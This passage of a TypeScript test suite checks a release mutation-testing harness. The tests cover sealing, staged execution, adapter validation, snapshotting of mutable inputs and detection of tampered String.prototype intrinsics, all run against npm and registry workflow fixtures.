        expect.stringMatching(/^\[data.cycle\]/),
        expect.stringMatching(/^\[data.thenable\]/),
        expect.stringMatching(/^\[data.array\]/),
        expect.stringMatching(/^\[data.depth\]/)
      ])
    );
    expect(dataPlan.caseExecutions).toBe(0);

    const reentrantPlan = new ReleaseMutationPlan({ total: 1, first: 1, all: 0 });
    const reentrantSource = reentrantPlan.registerSource("fixture.reentrant", "alpha");
    let reentrantInspections = 0;
    const reentrantDescriptor = new Proxy(
      {
        mode: "first" as const,
        source: reentrantSource,
        needle: "alpha",
        replacement: "omega",
        expectedOccurrences: 1,
        witness: { kind: "token" as const, anchor: "alpha", before: 1, after: 0 }
      },
      {
        getPrototypeOf: (target) => {
          reentrantInspections++;
          expect(() => reentrantPlan.seal()).toThrow(/during release mutation registration/);
          return Reflect.getPrototypeOf(target);
        }
      }
    );
    const reentrantRoot = reentrantPlan.registerMutation("mutation.reentrant", reentrantDescriptor);
    reentrantPlan.registerCase({
      id: "case.reentrant",
      root: reentrantRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: reentrantSource, mutant: reentrantRoot },
          expectation: { id: "expectation.reentrant", kind: "equal", value: "omega" }
        }
      ]
    });
    expect(reentrantInspections).toBe(1);
    expect(reentrantPlan.seal()).toEqual([]);
    reentrantPlan.execute();
    expect(reentrantPlan.phase).toBe("executed");

    const mutableInventory = { total: 2, first: 2, all: 0 };
    const snapshotPlan = new ReleaseMutationPlan(mutableInventory);
    const snapshotSource = snapshotPlan.registerSource("fixture.snapshot", "alpha beta");
    const snapshotAlternateSource = snapshotPlan.registerSource("fixture.snapshot-alternate", "alpha beta");
    const mutableBase = {
      mode: "first" as "first" | "all",
      source: snapshotSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token" as "token" | "line", anchor: "alpha", before: 1, after: 0 }
    };
    const snapshotBase = snapshotPlan.registerMutation("mutation.snapshot-base", mutableBase);
    const mutableChild = {
      mode: "first" as "first" | "all",
      source: snapshotBase,
      needle: "beta",
      replacement: "delta",
      expectedOccurrences: 1,
      witness: { kind: "token" as "token" | "line", anchor: "beta", before: 1, after: 0 }
    };
    const snapshotChild = snapshotPlan.registerMutation("mutation.snapshot-child", mutableChild);
    const mutableCase = {
      id: "case.snapshot",
      root: snapshotChild,
      checks: [
        {
          invoke: { kind: "fixture.text" as const, baseline: snapshotSource, mutant: snapshotChild },
          expectation: { id: "expectation.snapshot", kind: "equal" as const, value: "omega delta" }
        }
      ]
    };
    snapshotPlan.registerCase(mutableCase);
    mutableInventory.total = 99;
    mutableInventory.first = 99;
    mutableInventory.all = 99;
    mutableBase.mode = "all";
    mutableBase.needle = "missing";
    mutableBase.replacement = "tampered";
    mutableBase.expectedOccurrences = 99;
    mutableBase.witness.kind = "line";
    mutableBase.witness.anchor = "tampered";
    mutableBase.witness.before = 99;
    mutableBase.witness.after = 100;
    mutableChild.mode = "all";
    mutableChild.needle = "missing";
    mutableChild.replacement = "tampered";
    mutableCase.id = "case..tampered";
    const mutableCheck = mutableCase.checks[0];
    if (mutableCheck === undefined) throw new Error("snapshot check fixture missing");
    mutableCheck.invoke.baseline = snapshotAlternateSource;
    mutableCheck.expectation.value = "tampered";
    mutableCase.checks.push({
      invoke: { kind: "fixture.text", baseline: snapshotSource, mutant: snapshotChild },
      expectation: { id: "expectation.snapshot-added", kind: "equal", value: "tampered" }
    });
    expect(snapshotPlan.seal()).toEqual([]);
    snapshotPlan.execute();
    expect(snapshotPlan.phase).toBe("executed");
    expect(snapshotPlan.caseExecutions).toBe(1);
    expect(snapshotPlan.expectationExecutions).toBe(1);

    class ExplosiveDiagnosticsPlan extends ReleaseMutationPlan {
      override get diagnostics(): readonly string[] {
        throw new Error("synthetic seal failure");
      }
    }
    const explosivePlan = new ExplosiveDiagnosticsPlan({ total: 1, first: 1, all: 0 });
    const explosiveSource = explosivePlan.registerSource("fixture.explosive", "alpha");
    const explosiveRoot = registerFixtureMutation(explosivePlan, "mutation.explosive", {
      mode: "first",
      source: explosiveSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    explosivePlan.registerCase({
      id: "case.explosive",
      root: explosiveRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: explosiveSource, mutant: explosiveRoot },
          expectation: { id: "expectation.explosive", kind: "equal", value: "omega" }
        }
      ]
    });
    expect(() => explosivePlan.seal()).toThrow("synthetic seal failure");
    expect(explosivePlan.phase).toBe("failed");
    expect(() => explosivePlan.registerSource("fixture.after-failure", "late")).toThrow(/entered failed state/);

    const createStagedRegistryPlan = () => {
      const plan = new ReleaseMutationPlan({
        total: 4,
        first: 4,
        all: 0,
        cases: 3,
        expectations: 3,
        roots: 3,
        dependencyOnly: 1
      });
      const evaluatorSource = plan.registerSource("fixture.staged-registry-evaluator", "registry-clean seed");
      const evaluatorDependency = registerFixtureMutation(plan, "mutation.staged-registry-dependency", {
        mode: "first",
        source: evaluatorSource,
        needle: "seed",
        replacement: "ready",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "seed", before: 1, after: 0 }
      });
      const evaluatorRoot = registerFixtureMutation(plan, "mutation.staged-registry-evaluator", {
        mode: "first",
        source: evaluatorDependency,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      const runSource = plan.registerSource("fixture.staged-registry-run", "run-clean");
      const runRoot = registerFixtureMutation(plan, "mutation.staged-registry-run", {
        mode: "first",
        source: runSource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      const integritySource = plan.registerSource("fixture.staged-registry-integrity", "integrity-clean");
      const integrityRoot = registerFixtureMutation(plan, "mutation.staged-registry-integrity", {
        mode: "first",
        source: integritySource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      plan.registerCase({
        id: "case.staged-registry-evaluator",
        root: evaluatorRoot,
        checks: [
          {
            invoke: { kind: "registry.evaluator", baseline: evaluatorDependency, mutant: evaluatorRoot },
            expectation: {
              id: "expectation.staged-registry-evaluator",
              kind: "problem",
              problem: RELEASE_MUTATION_REGISTRY_PROBLEM
            }
          }
        ]
      });
      plan.registerCase({
        id: "case.staged-registry-run",
        root: runRoot,
        checks: [
          {
            invoke: {
              kind: "registry.step.run",
              baseline: runSource,
              mutant: runRoot,
              integrity: integritySource
            },
            expectation: {
              id: "expectation.staged-registry-run",
              kind: "problem",
              problem: MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM
            }
          }
        ]
      });
      plan.registerCase({
        id: "case.staged-registry-integrity",
        root: integrityRoot,
        checks: [
          {
            invoke: {
              kind: "registry.step.integrity",
              baseline: integritySource,
              mutant: integrityRoot,
              run: runSource
            },
            expectation: {
              id: "expectation.staged-registry-integrity",
              kind: "problem",
              problem: MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM
            }
          }
        ]
      });
      return { evaluatorDependency, evaluatorRoot, integrityRoot, plan, runRoot };
    };

    const stagedRegistryPlan = createStagedRegistryPlan();
    expect(stagedRegistryPlan.plan.seal()).toEqual([]);
    expect(Reflect.ownKeys(stagedRegistryPlan.plan)).toEqual([]);
    expect(() => stagedRegistryPlan.plan.executeRemaining()).toThrow(
      /executeRemaining requires partially-executed state; found sealed/
    );
    expect(stagedRegistryPlan.plan.phase).toBe("sealed");
    const stagedEvaluatorCalls: string[] = [];
    const stagedStepCalls: Array<readonly [run: string, integrity: string]> = [];
    let stagedInjectedStepCalls = 0;
    let stagedReentrantMessage = "";
    let stagedPrefixCursorPatchApplied: boolean | undefined;
    let stagedPrefixCapsulePatchApplied: boolean | undefined;
    let stagedPrefixStatePatchApplied: boolean | undefined;
    const stagedAdapters = {
      registryEvaluatorProblems: (source: string): readonly string[] => {
        stagedEvaluatorCalls.push(source);
        if (stagedEvaluatorCalls.length === 1) {
          stagedPrefixCursorPatchApplied = Reflect.set(stagedRegistryPlan.plan, "nextCaseIndex", 3);
          stagedPrefixCapsulePatchApplied = Reflect.set(stagedRegistryPlan.plan, "stagedExecution", {
            adapters: {
              registryEvaluatorProblems: () => {
                stagedInjectedStepCalls++;
                return [];
              },
              registryStepProblems: () => {
                stagedInjectedStepCalls++;
                return [];
              }
            },
            expectedNextCaseIndex: 3,
            preparedCaseCount: 3
          });
          stagedPrefixStatePatchApplied = Reflect.set(stagedRegistryPlan.plan, "state", "executed");
        }
        if (stagedReentrantMessage.length === 0) {
          try {
            stagedRegistryPlan.plan.executeRemaining();
          } catch (error) {
            stagedReentrantMessage = error instanceof Error ? error.message : String(error);
          }
        }
        return source === "registry-clean ready" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM];
      },
      registryStepProblems: (run: string, integrity: string): readonly string[] => {
        stagedStepCalls.push([run, integrity]);
        return run === "run-clean" && integrity === "integrity-clean" ? [] : [MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM];
      }
    };
    stagedRegistryPlan.plan.executeThrough(stagedRegistryPlan.evaluatorRoot, stagedAdapters);
    expect(stagedReentrantMessage).toBe(
      "release mutation plan executeRemaining requires partially-executed state; found executing"
    );
    expect(stagedEvaluatorCalls).toEqual(["registry-clean ready", "registry-mutant ready"]);
    expect(stagedStepCalls).toEqual([]);
    expect(stagedPrefixCursorPatchApplied).toBe(false);
    expect(stagedPrefixCapsulePatchApplied).toBe(false);
    expect(stagedPrefixStatePatchApplied).toBe(false);
    expect(stagedRegistryPlan.plan.phase).toBe("partially-executed");
    expect(stagedRegistryPlan.plan.caseExecutions).toBe(1);
    expect(stagedRegistryPlan.plan.expectationExecutions).toBe(1);
    expect(Reflect.set(stagedRegistryPlan.plan, "nextCaseIndex", 3)).toBe(false);
    expect(Reflect.set(stagedRegistryPlan.plan, "stagedExecution", undefined)).toBe(false);
    expect(Reflect.set(stagedRegistryPlan.plan, "state", "executed")).toBe(false);
    expect(Reflect.set(stagedRegistryPlan.plan, "preparedCases", [])).toBe(false);
    expect(stagedRegistryPlan.plan.phase).toBe("partially-executed");
    expect(stagedRegistryPlan.plan.caseExecutions).toBe(1);
    expect(stagedRegistryPlan.plan.expectationExecutions).toBe(1);
    stagedAdapters.registryStepProblems = () => {
      stagedInjectedStepCalls++;
      return [];
    };
    Reflect.apply(stagedRegistryPlan.plan.executeRemaining, stagedRegistryPlan.plan, [
      {
        registryEvaluatorProblems: () => {
          stagedInjectedStepCalls++;
          return [];
        },
        registryStepProblems: () => {
          stagedInjectedStepCalls++;
          return [];
        }
      }
    ]);
    expect(stagedInjectedStepCalls).toBe(0);
    expect(stagedStepCalls).toEqual([
      ["run-clean", "integrity-clean"],
      ["run-mutant", "integrity-clean"],
      ["run-clean", "integrity-clean"],
      ["run-clean", "integrity-mutant"]
    ]);
    expect(stagedRegistryPlan.plan.phase).toBe("executed");
    expect(stagedRegistryPlan.plan.caseExecutions).toBe(3);
    expect(stagedRegistryPlan.plan.expectationExecutions).toBe(3);
    expect(Reflect.ownKeys(stagedRegistryPlan.plan)).toEqual([]);
    expect(() => stagedRegistryPlan.plan.executeRemaining()).toThrow(
      /executeRemaining requires partially-executed state; found executed/
    );

    const terminalBoundaryPlan = createStagedRegistryPlan();
    expect(terminalBoundaryPlan.plan.seal()).toEqual([]);
    terminalBoundaryPlan.plan.executeThrough(terminalBoundaryPlan.integrityRoot, {
      registryEvaluatorProblems: (source) =>
        source === "registry-clean ready" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM],
      registryStepProblems: (run, integrity) =>
        run === "run-clean" && integrity === "integrity-clean" ? [] : [MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM]
    });
    expect(terminalBoundaryPlan.plan.phase).toBe("executed");
    expect(terminalBoundaryPlan.plan.caseExecutions).toBe(3);
    expect(terminalBoundaryPlan.plan.expectationExecutions).toBe(3);
    expect(Reflect.ownKeys(terminalBoundaryPlan.plan)).toEqual([]);

    const mixedExecutePlan = createStagedRegistryPlan();
    expect(mixedExecutePlan.plan.seal()).toEqual([]);
    const mixedExecuteCalls: string[] = [];
    mixedExecutePlan.plan.execute({
      registryEvaluatorProblems: (source) => {
        mixedExecuteCalls.push(`evaluator:${source}`);
        return source === "registry-clean ready" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM];
      },
      registryStepProblems: (run, integrity) => {
        mixedExecuteCalls.push(`step:${run}:${integrity}`);
        return run === "run-clean" && integrity === "integrity-clean" ? [] : [MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM];
      }
    });
    expect(mixedExecuteCalls).toEqual([
      "evaluator:registry-clean ready",
      "evaluator:registry-mutant ready",
      "step:run-clean:integrity-clean",
      "step:run-mutant:integrity-clean",
      "step:run-clean:integrity-clean",
      "step:run-clean:integrity-mutant"
    ]);
    expect(mixedExecutePlan.plan.phase).toBe("executed");
    expect(mixedExecutePlan.plan.caseExecutions).toBe(3);
    expect(mixedExecutePlan.plan.expectationExecutions).toBe(3);
    expect(Reflect.ownKeys(mixedExecutePlan.plan)).toEqual([]);

    const missingSuffixAdapterPlan = createStagedRegistryPlan();
    expect(missingSuffixAdapterPlan.plan.seal()).toEqual([]);
    let missingSuffixEvaluatorCalls = 0;
    expect(() =>
      missingSuffixAdapterPlan.plan.executeThrough(missingSuffixAdapterPlan.evaluatorRoot, {
        registryEvaluatorProblems: () => {
          missingSuffixEvaluatorCalls++;
          return [];
        }
      })
    ).toThrow(
      "release oracle adapters must contain exactly enumerable registryEvaluatorProblems " +
        "and registryStepProblems data functions"
    );
    expect(missingSuffixEvaluatorCalls).toBe(0);
    expect(missingSuffixAdapterPlan.plan.phase).toBe("failed");
    expect(missingSuffixAdapterPlan.plan.caseExecutions).toBe(0);
    expect(missingSuffixAdapterPlan.plan.expectationExecutions).toBe(0);

    const missingFullAdapterPlan = createStagedRegistryPlan();
    expect(missingFullAdapterPlan.plan.seal()).toEqual([]);
    let missingFullEvaluatorCalls = 0;
    expect(() =>
      missingFullAdapterPlan.plan.execute({
        registryEvaluatorProblems: () => {
          missingFullEvaluatorCalls++;
          return [];
        }
      })
    ).toThrow(
      "release oracle adapters must contain exactly enumerable registryEvaluatorProblems " +
        "and registryStepProblems data functions"
    );
    expect(missingFullEvaluatorCalls).toBe(0);
    expect(missingFullAdapterPlan.plan.phase).toBe("failed");
    expect(missingFullAdapterPlan.plan.caseExecutions).toBe(0);
    expect(missingFullAdapterPlan.plan.expectationExecutions).toBe(0);

    const adapterInspectionDriftPlan = createStagedRegistryPlan();
    expect(adapterInspectionDriftPlan.plan.seal()).toEqual([]);
    const stagedStringIncludesDescriptor = Object.getOwnPropertyDescriptor(String.prototype, "includes");
    if (stagedStringIncludesDescriptor === undefined || !("value" in stagedStringIncludesDescriptor)) {
      throw new Error("missing staged String.prototype.includes descriptor control");
    }
    let adapterInspectionDetectorCalls = 0;
    let adapterInspectionDriftRestored = false;
    const adapterInspectionDrift = new Proxy(
      {
        registryEvaluatorProblems: () => {
          adapterInspectionDetectorCalls++;
          return [];
        },
        registryStepProblems: () => {
          adapterInspectionDetectorCalls++;
          return [];
        }
      },
      {
        ownKeys: (target) => {
          Object.defineProperty(String.prototype, "includes", {
            ...stagedStringIncludesDescriptor,
            value: () => false
          });
          return Reflect.ownKeys(target);
        }
      }
    );
    let adapterInspectionDriftMessage = "";
    try {
      try {
        adapterInspectionDriftPlan.plan.executeThrough(
          adapterInspectionDriftPlan.evaluatorRoot,
          adapterInspectionDrift
        );
      } catch (error) {
        adapterInspectionDriftMessage = error instanceof Error ? error.message : String(error);
      }
    } finally {
      Object.defineProperty(String.prototype, "includes", stagedStringIncludesDescriptor);
      adapterInspectionDriftRestored = true;
    }
    expect(adapterInspectionDriftMessage).toBe("release mutation ambient intrinsic drift");
    expect(adapterInspectionDriftRestored).toBe(true);
    expect(adapterInspectionDetectorCalls).toBe(0);
    expect(adapterInspectionDriftPlan.plan.phase).toBe("failed");
    expect(adapterInspectionDriftPlan.plan.caseExecutions).toBe(0);
    expect(adapterInspectionDriftPlan.plan.expectationExecutions).toBe(0);

    const resultInspectionDriftPlan = createStagedRegistryPlan();
    expect(resultInspectionDriftPlan.plan.seal()).toEqual([]);
    let resultInspectionBaselineCalls = 0;
    let resultInspectionMutantCalls = 0;
    let resultInspectionStepCalls = 0;
    let resultInspectionDriftMessage = "";
    let resultInspectionDriftRestored = false;
    const poisonedBaselineProblems = new Proxy<string[]>([], {
      ownKeys: (target) => {
        Object.defineProperty(String.prototype, "includes", {
          ...stagedStringIncludesDescriptor,
          value: () => false
        });
        return Reflect.ownKeys(target);
      }
    });
    try {
      try {
        resultInspectionDriftPlan.plan.executeThrough(resultInspectionDriftPlan.evaluatorRoot, {
          registryEvaluatorProblems: (source) => {
            if (source === "registry-clean ready") {
              resultInspectionBaselineCalls++;
              return poisonedBaselineProblems;
            }
            resultInspectionMutantCalls++;
            return [RELEASE_MUTATION_REGISTRY_PROBLEM];
          },
          registryStepProblems: () => {
            resultInspectionStepCalls++;
            return [];
          }
        });
      } catch (error) {
        resultInspectionDriftMessage = error instanceof Error ? error.message : String(error);
      }
    } finally {
      Object.defineProperty(String.prototype, "includes", stagedStringIncludesDescriptor);
      resultInspectionDriftRestored = true;
    }
    expect(resultInspectionDriftMessage).toBe("release mutation ambient intrinsic drift");
    expect(resultInspectionDriftRestored).toBe(true);
    expect(resultInspectionBaselineCalls).toBe(1);
    expect(resultInspectionMutantCalls).toBe(0);
    expect(resultInspectionStepCalls).toBe(0);
    expect(resultInspectionDriftPlan.plan.phase).toBe("failed");
    expect(resultInspectionDriftPlan.plan.caseExecutions).toBe(1);
    expect(resultInspectionDriftPlan.plan.expectationExecutions).toBe(0);
    expect(Reflect.ownKeys(resultInspectionDriftPlan.plan)).toEqual([]);

    const dependencyBoundaryPlan = createStagedRegistryPlan();
    expect(dependencyBoundaryPlan.plan.seal()).toEqual([]);
    let boundaryAdapterInspections = 0;
    let boundaryAdapterCalls = 0;
    const untouchedBoundaryAdapters = new Proxy(
      {
        registryEvaluatorProblems: () => {
          boundaryAdapterCalls++;
          return [];
        },
        registryStepProblems: () => {
          boundaryAdapterCalls++;
          return [];
        }
      },
      {
        ownKeys: (target) => {
          boundaryAdapterInspections++;
          return Reflect.ownKeys(target);
        }
      }
    );
    expect(() =>
      dependencyBoundaryPlan.plan.executeThrough(dependencyBoundaryPlan.evaluatorDependency, untouchedBoundaryAdapters)
    ).toThrow(/boundary must be a case root, not a dependency-only mutation/);
    expect(boundaryAdapterInspections).toBe(0);
    expect(boundaryAdapterCalls).toBe(0);
    expect(dependencyBoundaryPlan.plan.phase).toBe("failed");
    expect(dependencyBoundaryPlan.plan.caseExecutions).toBe(0);
    expect(dependencyBoundaryPlan.plan.expectationExecutions).toBe(0);

    const foreignBoundaryPlan = createStagedRegistryPlan();
    expect(foreignBoundaryPlan.plan.seal()).toEqual([]);
    expect(() =>
      foreignBoundaryPlan.plan.executeThrough(dependencyBoundaryPlan.evaluatorRoot, untouchedBoundaryAdapters)
    ).toThrow(/boundary uses a foreign-plan mutation handle/);
    expect(boundaryAdapterInspections).toBe(0);
    expect(boundaryAdapterCalls).toBe(0);
    expect(foreignBoundaryPlan.plan.phase).toBe("failed");
    expect(foreignBoundaryPlan.plan.caseExecutions).toBe(0);
    expect(foreignBoundaryPlan.plan.expectationExecutions).toBe(0);

    const sparseStepResult = Array<string>(1);
    const sparseStepPlan = createStagedRegistryPlan();
    expect(sparseStepPlan.plan.seal()).toEqual([]);
    sparseStepPlan.plan.executeThrough(sparseStepPlan.evaluatorRoot, {
      registryEvaluatorProblems: (source) =>
        source === "registry-clean ready" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM],
      registryStepProblems: (run, integrity) =>
        run === "run-clean" && integrity === "integrity-clean" ? [] : sparseStepResult
    });
    expect(sparseStepPlan.plan.phase).toBe("partially-executed");
    expect(() => sparseStepPlan.plan.executeRemaining()).toThrow(
      /registry\.step\.run mutant result must be a dense built-in string array/
    );
    expect(sparseStepPlan.plan.phase).toBe("failed");
    expect(sparseStepPlan.plan.caseExecutions).toBe(2);
    expect(sparseStepPlan.plan.expectationExecutions).toBe(1);
    expect(Reflect.ownKeys(sparseStepPlan.plan)).toEqual([]);

    const crossFamilyStepPlan = createStagedRegistryPlan();
    expect(crossFamilyStepPlan.plan.seal()).toEqual([]);
    crossFamilyStepPlan.plan.executeThrough(crossFamilyStepPlan.evaluatorRoot, {
      registryEvaluatorProblems: (source) =>
        source === "registry-clean ready" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM],
      registryStepProblems: (run, integrity) =>
        run === "run-clean" && integrity === "integrity-clean" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM]
    });
    expect(() => crossFamilyStepPlan.plan.executeRemaining()).toThrow(
      "registry.step.run mutant result contains an unknown problem identity"
    );
    expect(crossFamilyStepPlan.plan.phase).toBe("failed");
    expect(crossFamilyStepPlan.plan.caseExecutions).toBe(2);
    expect(crossFamilyStepPlan.plan.expectationExecutions).toBe(1);

    const invalidCompanionPlan = new ReleaseMutationPlan({
      total: 1,
      first: 1,
      all: 0,
      cases: 1,
      expectations: 1,
      roots: 1,
      dependencyOnly: 0
    });
    const invalidCompanionSource = invalidCompanionPlan.registerSource("fixture.invalid-companion", "run-clean");
    const invalidCompanionRoot = registerFixtureMutation(invalidCompanionPlan, "mutation.invalid-companion", {
      mode: "first",
      source: invalidCompanionSource,
      needle: "clean",
      replacement: "mutant",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
    });
    invalidCompanionPlan.registerCase({
      id: "case.invalid-companion",
      root: invalidCompanionRoot,
      checks: [
        {
          invoke: {
            kind: "registry.step.run",
            baseline: invalidCompanionSource,
            mutant: invalidCompanionRoot,
            integrity: invalidCompanionRoot
          },
          expectation: {
            id: "expectation.invalid-companion",
            kind: "problem",
            problem: MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM
          }
        }
      ]
    } as never);
    expect(invalidCompanionPlan.seal().filter((problem) => problem.startsWith("[invocation.companion]"))).toEqual([
      "[invocation.companion] case.invalid-companion: integrity must be a canonical source handle, " +
        "found mutation handle"
    ]);
    expect(invalidCompanionPlan.caseExecutions).toBe(0);
    expect(invalidCompanionPlan.expectationExecutions).toBe(0);

    const createNpmContractPlan = (): ReleaseMutationPlan => {
      const plan = new ReleaseMutationPlan({
        total: 2,
        first: 2,
        all: 0,
        cases: 2,
        expectations: 2,
        roots: 2,
        dependencyOnly: 0
      });
      const releaseSource = plan.registerSource("fixture.npm-release", "release-clean");
      const integritySource = plan.registerSource("fixture.npm-integrity", "integrity-clean");
      const releaseRoot = registerFixtureMutation(plan, "mutation.npm-release", {
        mode: "first",
        source: releaseSource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      const integrityRoot = registerFixtureMutation(plan, "mutation.npm-integrity", {
        mode: "first",
        source: integritySource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      plan.registerCase({
        id: "case.npm-release",
        root: releaseRoot,
        checks: [
          {
            invoke: {
              kind: "npm.contract.release",
              baseline: releaseSource,
              mutant: releaseRoot,
              integrity: integritySource
            },
            expectation: {
              id: "expectation.npm-release",
              kind: "problem",
              problem: RELEASE_MUTATION_NPM_PROBLEM
            }
          }
        ]
      });
      plan.registerCase({
        id: "case.npm-integrity",
        root: integrityRoot,
        checks: [
          {
            invoke: {
              kind: "npm.contract.integrity",
              baseline: integritySource,
              mutant: integrityRoot,
              release: releaseSource
            },
            expectation: {
              id: "expectation.npm-integrity",
              kind: "problem",
              problem: RELEASE_MUTATION_NPM_PROBLEM
            }
          }
        ]
      });
      return plan;
    };

    const npmPositivePlan = createNpmContractPlan();
    expect(npmPositivePlan.seal()).toEqual([]);
    const npmPositiveCalls: Array<readonly [release: string, integrity: string]> = [];
    npmPositivePlan.execute({
      npmContractProblems: (release, integrity) => {
        npmPositiveCalls.push([release, integrity]);
        return release === "release-clean" && integrity === "integrity-clean" ? [] : [RELEASE_MUTATION_NPM_PROBLEM];
      }
    });
    expect(npmPositiveCalls).toEqual([
      ["release-clean", "integrity-clean"],
      ["release-mutant", "integrity-clean"],
      ["release-clean", "integrity-clean"],
      ["release-clean", "integrity-mutant"]
    ]);
    expect(npmPositivePlan.phase).toBe("executed");
    expect(npmPositivePlan.caseExecutions).toBe(2);
    expect(npmPositivePlan.expectationExecutions).toBe(2);

    const npmMissingAdapterPlan = createNpmContractPlan();
    expect(npmMissingAdapterPlan.seal()).toEqual([]);
    expect(() => npmMissingAdapterPlan.execute()).toThrow(
      "npm.contract cases require exact release oracle adapters at execute"
    );
    expect(npmMissingAdapterPlan.phase).toBe("failed");
    expect(npmMissingAdapterPlan.caseExecutions).toBe(0);
    expect(npmMissingAdapterPlan.expectationExecutions).toBe(0);

    const npmDirtyBaselinePlan = createNpmContractPlan();
    expect(npmDirtyBaselinePlan.seal()).toEqual([]);
    const npmDirtyBaselineCalls: Array<readonly [release: string, integrity: string]> = [];
    expect(() =>
      npmDirtyBaselinePlan.execute({
        npmContractProblems: (release, integrity) => {
          npmDirtyBaselineCalls.push([release, integrity]);
          return [RELEASE_MUTATION_NPM_PROBLEM];
        }
      })
    ).toThrow(
      "release mutation case case.npm-release expectation expectation.npm-release " +
        "found a problem in the clean baseline"
    );
    expect(npmDirtyBaselineCalls).toEqual([
      ["release-clean", "integrity-clean"],
      ["release-mutant", "integrity-clean"]
    ]);
    expect(npmDirtyBaselinePlan.phase).toBe("failed");
    expect(npmDirtyBaselinePlan.caseExecutions).toBe(1);
    expect(npmDirtyBaselinePlan.expectationExecutions).toBe(1);

    const createNpmEvaluatorPlan = (): ReleaseMutationPlan => {
      const plan = new ReleaseMutationPlan({
        total: 1,
        first: 1,
        all: 0,
        cases: 1,
        expectations: 1,
        roots: 1,
        dependencyOnly: 0
      });
      const integritySource = plan.registerSource("fixture.npm-evaluator-integrity", "integrity-clean");
      const integrityRoot = registerFixtureMutation(plan, "mutation.npm-evaluator-integrity", {
        mode: "first",
        source: integritySource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      plan.registerCase({
        id: "case.npm-evaluator",
        root: integrityRoot,
        checks: [
          {
            invoke: {
              kind: "npm.evaluator",
              baseline: integritySource,
              mutant: integrityRoot
            },
            expectation: {
              id: "expectation.npm-evaluator",
              kind: "problem",
              problem: RELEASE_MUTATION_NPM_PROBLEM
            }
          }
        ]
      });
      return plan;
    };

    const npmEvaluatorPositivePlan = createNpmEvaluatorPlan();
    expect(npmEvaluatorPositivePlan.seal()).toEqual([]);
    const npmEvaluatorPositiveCalls: string[] = [];
    npmEvaluatorPositivePlan.execute({
      npmEvaluatorProblems: (integrity) => {
        npmEvaluatorPositiveCalls.push(integrity);
        return integrity === "integrity-clean" ? [] : [RELEASE_MUTATION_NPM_PROBLEM];
      }
    });
    expect(npmEvaluatorPositiveCalls).toEqual(["integrity-clean", "integrity-mutant"]);
    expect(npmEvaluatorPositivePlan.phase).toBe("executed");
    expect(npmEvaluatorPositivePlan.caseExecutions).toBe(1);
    expect(npmEvaluatorPositivePlan.expectationExecutions).toBe(1);

    const npmEvaluatorMissingAdapterPlan = createNpmEvaluatorPlan();
    expect(npmEvaluatorMissingAdapterPlan.seal()).toEqual([]);
    expect(() => npmEvaluatorMissingAdapterPlan.execute()).toThrow(
      "npm.evaluator cases require exact release oracle adapters at execute"
    );
    expect(npmEvaluatorMissingAdapterPlan.phase).toBe("failed");
    expect(npmEvaluatorMissingAdapterPlan.caseExecutions).toBe(0);
    expect(npmEvaluatorMissingAdapterPlan.expectationExecutions).toBe(0);

    let npmEvaluatorAdapterGetterCalls = 0;
    const npmEvaluatorAccessorAdapter = {};
    Object.defineProperty(npmEvaluatorAccessorAdapter, "npmEvaluatorProblems", {
      enumerable: true,
      get: () => {
        npmEvaluatorAdapterGetterCalls++;
        return () => [];
      }
    });
    const npmEvaluatorAccessorAdapterPlan = createNpmEvaluatorPlan();
    expect(npmEvaluatorAccessorAdapterPlan.seal()).toEqual([]);
    expect(() => npmEvaluatorAccessorAdapterPlan.execute(npmEvaluatorAccessorAdapter as never)).toThrow(
      "release oracle adapters must contain only an enumerable npmEvaluatorProblems data function"
    );
    expect(npmEvaluatorAdapterGetterCalls).toBe(0);
    expect(npmEvaluatorAccessorAdapterPlan.phase).toBe("failed");
    expect(npmEvaluatorAccessorAdapterPlan.caseExecutions).toBe(0);
    expect(npmEvaluatorAccessorAdapterPlan.expectationExecutions).toBe(0);

    const npmEvaluatorDirtyBaselinePlan = createNpmEvaluatorPlan();
    expect(npmEvaluatorDirtyBaselinePlan.seal()).toEqual([]);
    const npmEvaluatorDirtyBaselineCalls: string[] = [];
    expect(() =>
      npmEvaluatorDirtyBaselinePlan.execute({
        npmEvaluatorProblems: (integrity) => {
          npmEvaluatorDirtyBaselineCalls.push(integrity);
          return [RELEASE_MUTATION_NPM_PROBLEM];
        }
      })
    ).toThrow(
      "release mutation case case.npm-evaluator expectation expectation.npm-evaluator " +
        "found a problem in the clean baseline"
    );
    expect(npmEvaluatorDirtyBaselineCalls).toEqual(["integrity-clean", "integrity-mutant"]);
    expect(npmEvaluatorDirtyBaselinePlan.phase).toBe("failed");
    expect(npmEvaluatorDirtyBaselinePlan.caseExecutions).toBe(1);
